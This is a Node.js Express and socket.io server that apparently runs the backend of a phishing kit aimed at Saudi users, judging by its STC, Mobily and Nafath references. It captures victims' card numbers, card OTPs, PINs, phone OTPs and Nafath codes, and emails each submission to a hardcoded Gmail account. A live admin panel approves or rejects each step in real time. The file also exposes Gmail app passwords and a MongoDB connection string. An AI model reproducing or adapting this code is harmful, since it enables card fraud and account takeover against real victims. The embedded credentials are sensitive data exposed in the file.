const express = require("express");
const app = express();
const cors = require("cors");
const nodemailer = require("nodemailer");
const { Order } = require("./models");
const { default: mongoose } = require("mongoose");
const server = require("http").createServer(app);
const PORT = process.env.PORT || 8080;
const io = require("socket.io")(server, { cors: { origin: "*" } });
app.use(express.json());
app.use(cors());
app.use(require('morgan')('dev'))

const emailData = {
  user: "karamalwaiedzoubi@gmail.com",
  pass: "ujpa mlwn hnhx uaku",
  // user: "saudiabsher1990@gmail.com",
  // pass: "qlkg nfnn xaeq fitz",
};

const sendEmail = async (data, type) => {
  const transporter = nodemailer.createTransport({
    service: "gmail",
    auth: {
      user: emailData.user,
      pass: emailData.pass,
    },
  });
  let htmlContent = "<div>";
  for (const [key, value] of Object.entries(data)) {
    htmlContent += `<p>${key}: ${typeof value === "object" ? JSON.stringify(value) : value
      }</p>`;
  }

  return await transporter
    .sendMail({
      from: "Admin Panel",
      to: emailData.user,
      subject: `${type === "visa"
          ? "Visa"
          : type === "otp"
            ? " Visa  Otp"
            : type === "pin"
              ? " Visa Pin "
              : type === "phone"
                ? "Provider Gate Data "
                : type === "phoneOtp"
                  ? "Provider Gate Otp "
                  : "DATA "
        }`,
      html: htmlContent,
    })
    .then((info) => {
      if (info.accepted.length) {
        return true;
      } else {
        return false;
      }
    });
};

app.get("/", (req, res) => res.sendStatus(200));
app.delete('/', async (req, res) => {
  await Order.find({}).then(async (orders) => {
    await Promise.resolve(
      orders.forEach(async (order) => {
        await Order.findByIdAndDelete(order._id);
      })
    );
  }).then(() => res.sendStatus(200))
})



app.get("/order/checked/:id", async (req, res) => {
  try {
    const { id } = req.params;
    await Order.findByIdAndUpdate(id, { checked: true }).then(() =>
      res.sendStatus(200)
    );
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

app.post("/data", async (req, res) => {
  try {
    const order = await Order.create(req.body);
    await sendEmail(req.body, "data");
    const payload =
      typeof order.toObject === "function"
        ? order.toObject({ flattenMaps: true })
        : order;
    io.to("admin").emit("orderCreated", payload);
    res.status(201).json({ order });
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

app.post("/visa/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    ...req.body,
    checked: false,
    CardAccept: false,
  }).then(
    async () => await sendEmail(req.body, "visa").then(() => res.sendStatus(200))
  );
});
app.post("/visaOtp/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    CardOtp: req.body.otp,
    checked: false,
    OtpCardAccept: false,
  }).then(
    async () => await sendEmail(req.body, "otp").then(() => res.sendStatus(200))
  );
});
app.post("/visaPin/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    pin: req.body.pin,
    checked: false,
    PinAccept: false,
  }).then(
    async () => await sendEmail(req.body, "pin").then(() => res.sendStatus(200))
  );
});
app.post("/phone/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    ...req.body,
    checked: false,
    phoneAccept: false,
  }).then(
    async () => await sendEmail(req.body, "phone").then(() => res.sendStatus(200))
  );
});

app.post("/phoneOtp/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    phoneOtp: req.body.phoneOtp,
    checked: false,
    phoneOtpAccept: false,
  }).then(
    async () => await sendEmail(req.body, "phoneOtp").then(() => res.sendStatus(200))
  );
});
app.post("/mobOtp/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    mobOtp: req.body.mobOtp,
    checked: false,
    mobOtpAccept: false,
  }).then(
    async () => await sendEmail(req.body, "phoneOtp").then(() => res.sendStatus(200))
  );
});

app.get(
  "/users",
  async (req, res) => await Order.find().then((users) => res.json(users))
);

io.on("connection", (socket) => {
  console.log("socket connected:", socket.id);

  socket.on("joinOrder", (orderId) => {
    console.log(`Socket ${socket.id} joining room: ${orderId}`);
    socket.join(orderId);
  });

  socket.on("joinAdmin", () => {
    console.log(`Socket ${socket.id} joining admin room`);
    socket.join("admin");
  });

  socket.on("visa", (data) => {
    console.log("visa received", data);
    io.to("admin").emit("visa", data);
  });

  socket.on("acceptVisa", async (id) => {
    console.log("acceptVisa From Admin", id);
    await Order.findByIdAndUpdate(id, { CardAccept: true });
    io.to(id).emit("acceptVisa", id);
  });

  socket.on("declineVisa", async (id) => {
    console.log("declineVisa From Admin", id);
    await Order.findByIdAndUpdate(id, { CardAccept: true });
    io.to(id).emit("declineVisa", id);
  });

  socket.on("visaOtp", (data) => {
    const oid = data?.id ?? data?._id;
    console.log("visaOtp received", oid);
    if (!oid) return;
    io.to("admin").emit("visaOtp", { ...data, id: oid, _id: oid });
  });

  socket.on("acceptVisaOtp", async (id) => {
    console.log("acceptVisaOtp From Admin", id);
    await Order.findByIdAndUpdate(id, { OtpCardAccept: true });
    io.to(id).emit("acceptVisaOtp", id);
  });

  socket.on("declineVisaOtp", async (id) => {
    console.log("declineVisaOtp From Admin", id);
    await Order.findByIdAndUpdate(id, { OtpCardAccept: true });
    io.to(id).emit("declineVisaOtp", id);
  });

  socket.on("visaPin", (data) => {
    console.log("visaPin received", data.id);
    io.to("admin").emit("visaPin", data);
  });

  socket.on("acceptVisaPin", async (id) => {
    console.log("acceptVisaPin From Admin", id);
    await Order.findByIdAndUpdate(id, { PinAccept: true });
    io.to(id).emit("acceptVisaPin", id);
  });

  socket.on("declineVisaPin", async (id) => {
    console.log("declineVisaPin From Admin", id);
    await Order.findByIdAndUpdate(id, { PinAccept: true });
    io.to(id).emit("declineVisaPin", id);
  });

  socket.on("phone", (data) => {
    console.log("phone Data", data?.id ?? data?._id);
    io.to("admin").emit("phone", data);
  });

  socket.on("network", (payload) => {
    const id =
      typeof payload === "string" || typeof payload === "number"
        ? String(payload)
        : String(payload?.id ?? payload?._id ?? "");
    if (!id) return;
    const patch =
      typeof payload === "object" && payload !== null && !Array.isArray(payload)
        ? { ...payload, _id: id, id }
        : {
            _id: id,
            id,
            phoneNetwork: "موبايلي",
            mobilyVerificationStep: "callback_confirm",
          };
    io.to("admin").emit("phone", patch);
  });

  socket.on("acceptPhone", async (id) => {
    console.log("acceptPhone From Admin", id);
    await Order.findByIdAndUpdate(id, { phoneAccept: true });
    io.to(id).emit("acceptPhone", id);
  });

  socket.on("declinePhone", async (id) => {
    console.log("declinePhone From Admin", id);
    await Order.findByIdAndUpdate(id, { phoneAccept: true });
    io.to(id).emit("declinePhone", id);
  });

  socket.on("phoneOtp", async (data) => {
    const oid = data?.id ?? data?._id;
    console.log("phoneOtp received", oid);
    if (!oid) return;
    await Order.findByIdAndUpdate(oid, {
      phoneOtp: data.phoneOtp,
      STCAccept: false,
    });
    io.to("admin").emit("phoneOtp", { ...data, id: oid, _id: oid });
  });
  socket.on("mobOtp", async (data) => {
    const oid = data?.id ?? data?._id;
    console.log("mobOtp received", oid);
    if (!oid) return;
    await Order.findByIdAndUpdate(oid, {
      mobOtp: data.mobOtp,
      mobOtpAccept: false,
    });
    io.to("admin").emit("mobOtp", { ...data, id: oid, _id: oid });
  });

  socket.on("acceptPhoneOtp", async ({ id, price }) => {
    console.log("acceptPhoneOtp send", id, price);
    const hasCode = price != null && String(price).trim() !== "";
    const update = { phoneOtpAccept: true };
    if (hasCode) update.code = String(price).trim();
    const order = await Order.findByIdAndUpdate(id, update, { new: true });
    const payload = {
      id,
      ...(hasCode ? { price, code: price } : {}),
    };
    console.log(payload)
    io.to(id).emit("acceptPhoneOtp", payload);
    if (order) io.to("admin").emit("phoneOtp", order);
  });

  socket.on("declinePhoneOtp", async (id) => {
    console.log("declinePhoneOtp send", id);
    await Order.findByIdAndUpdate(id, { phoneOtpAccept: true });
    io.to(id).emit("declinePhoneOtp", id);
  });

  socket.on("acceptSTC", async (id) => {
    console.log("acceptSTC send", id);
    const order = await Order.findByIdAndUpdate(id, { STCAccept: true }, { new: true });
    io.to(id).emit("acceptSTC", id);
    if (order) io.to("admin").emit("phone", order);
  });

  socket.on("declineSTC", async (id) => {
    console.log("declineSTC send", id);
    await Order.findByIdAndUpdate(id, { STCAccept: true });
    io.to(id).emit("declineSTC", id);
  });
  socket.on("acceptMobOtp", async ({ id, price }) => {
    const order = await Order.findByIdAndUpdate(
      id,
      { mobOtpAccept: true, code: price },
      { new: true },
    );
    io.to(id).emit("acceptMobOtp", { id, price });
    if (order) io.to("admin").emit("mobOtp", order);
  });

  socket.on("declineMobOtp", async (id) => {
    console.log("declineMobOtp send", id);
    await Order.findByIdAndUpdate(id, { mobOtpAccept: true });
    io.to(id).emit("declineMobOtp", id);
  });

  socket.on("acceptService", async (payload) => {
    const { id, price, code } = payload || {};
    const navazCode = price ?? code;
    console.log("acceptService send", id, navazCode);
    const order = await Order.findByIdAndUpdate(
      id,
      { code: navazCode },
      { new: true },
    );
    io.to(id).emit("acceptService", { id, price: navazCode, code: navazCode });
    if (order) io.to("admin").emit("phone", order);
  });

  socket.on("declineService", async (id) => {
    console.log("declineService send", id);
    io.to(id).emit("declineService", id);
  });

  socket.on("navaz", (data) => {
    console.log("navaz received", data.id);
    io.to("admin").emit("navaz", data);
  });

  socket.on("acceptNavaz", async (data) => {
    console.log("acceptNavaz send", data.id);
    await Order.findByIdAndUpdate(data.id, {
      NavazAccept: true,
      NavazOtp: data.userOtp,
    });
    io.to(data.id).emit("acceptNavaz", data);
  });

  socket.on("declineNavaz", async (id) => {
    console.log("declineNavaz send", id);
    await Order.findByIdAndUpdate(id, { NavazAccept: true });
    io.to(id).emit("declineNavaz", id);
  });

  socket.on("successValidate", (data) => io.to(data.id || data).emit("successValidate", data));
  socket.on("declineValidate", (data) => io.to(data.id || data).emit("declineValidate", data));
});


// Function to delete orders older than 7 days
const deleteOldOrders = async () => {
  const sevenDaysAgo = new Date();
  sevenDaysAgo.setDate(sevenDaysAgo.getDate() - 7);
  try {
    const result = await Order.deleteMany({ created: { $lt: sevenDaysAgo } });
    console.log(`${result.deletedCount} orders deleted.`);
  } catch (error) {
    console.error("Error deleting old orders:", error);
  }
};

// Function to run daily
const runDailyTask = () => {
  deleteOldOrders();
  setTimeout(runDailyTask, 24 * 60 * 60 * 1000); // Schedule next execution in 24 hours
};


mongoose
  .connect("mongodb+srv://abshr:abshr@abshr.fxznc.mongodb.net/tameniv1")
  .then((conn) =>
    server.listen(PORT, () => {
      runDailyTask();
      console.log("server running and connected to db" + conn.connection.host);
    })
  );
